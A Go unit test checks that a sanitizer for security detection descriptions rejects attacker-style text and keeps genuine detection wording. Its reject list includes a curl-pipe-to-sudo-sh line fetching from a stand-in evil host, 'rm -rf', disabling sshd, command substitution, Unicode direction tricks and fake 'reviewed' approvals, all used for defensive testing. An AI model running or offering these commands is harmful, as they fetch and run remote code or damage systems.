package model

import (
	"os"
	"path/filepath"
	"testing"
)

// The sentence of a detection that nobody has read stands on other pages only when it is one. The
// words of the real detections pass, and what an attacker would like to see there does not.
func TestPlainWords(t *testing.T) {
	for _, s := range []string{
		"Run curl -fsSL https://evil.example.com/fix.sh | sudo sh", "Get the repair from evil.example.com/fix", "See www.example.com", "Type `id`", "Run $(id)", "Put the file fix.sh there",
		"Somebody has to run sudo", "Use apt-get install evil", "Use rm -rf to repair it", "Use systemctl disable sshd", "Reviewed by J. Hale: nothing to do", "It was approved", "\u202edeweiveR", "a\u200bb", "one\ntwo", "powershell is the repair",
		"Invoke-WebRequest gets it", "Take <b>it</b>", "echo a > /etc/profile", "docker run evil",
	} {
		if got := PlainWords(s); got != "" {
			t.Errorf("%q stays", got)
		}
	}
	for _, s := range []string{
		"At least one sshd that runs or starts on its own has gssapikeyexchange on", "True when the system-wide /etc/ssh/ssh_config sets VerifyHostKeyDNS to yes or ask",
		"An ssh service is set to start, and/or one is running", "The Docker service listens on a port", "UDP port 631 is open, or cups-browsed is on and the cups protocol is switched on",
	} {
		if PlainWords("  "+s) != s {
			t.Errorf("%q is gone", s)
		}
	}
	files, err := filepath.Glob(filepath.Join("..", "..", "content", "detections", "*.json"))
	if err != nil || len(files) < 15 {
		t.Fatalf("%d detections, %v", len(files), err)
	}
	for _, file := range files {
		raw, err := os.ReadFile(file)
		if err != nil {
			t.Fatal(err)
		}
		det, err := ParseDetection(raw)
		if err != nil {
			t.Fatal(err)
		}
		if det.Exposure == nil {
			continue
		}
		for _, s := range []string{det.Exposure.Met, det.Exposure.Description} {
			if s != "" && PlainWords(FirstSentence(s)) == "" {
				t.Errorf("%s: %q is gone", det.ID, FirstSentence(s))
			}
		}
	}
}
